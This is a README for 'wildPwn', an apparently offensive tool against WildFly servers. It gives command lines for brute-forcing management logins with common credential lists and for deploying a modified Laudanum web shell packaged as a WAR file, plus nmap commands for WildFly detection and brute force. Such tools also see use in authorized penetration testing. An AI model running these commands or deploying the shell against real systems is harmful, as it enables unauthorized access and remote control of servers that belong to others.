# wildPwn - WildFly Exploitation Tool
It is a tool for WildFly. Tool can be used to brute force or shell deploy. *wildPwn.war* contains modified Laudanum Shell. *userList.txt* contains common usernames and *passList.txt* contains common passwords.

## Credits
- Original project by **hlldz**
- Python 3 version by **Vincent Yiu (@vysecurity) - SYON Security**

# Usage
Bruteforce
```
python3 wildPwn.py -m brute --target <TARGET> -user <USERNAME LIST> -pass <PASSWORD LIST> 
```

Shell Deploy
```
python3 wildPwn.py -m deploy --target <TARGET> --port <PORT> -u <USERNAME> -p <PASSWORD>
```

# Details
https://artofpwn.com/wildfly-exploitation.html

# Video
[![PoC Video](https://i.ytimg.com/vi/kTsPwA7QhLU/maxresdefault.jpg)](https://www.youtube.com/watch?v=kTsPwA7QhLU)

# Nmap Scripts
Detection
```
nmap --script wildfly-detect <TARGET>
```

Brute Force
```
nmap -p 9990 --script wildfly-brute --script-args "userdb=usernameList.txt,passdb=passList.txt,hostname=domain.com" <TARGET>
```
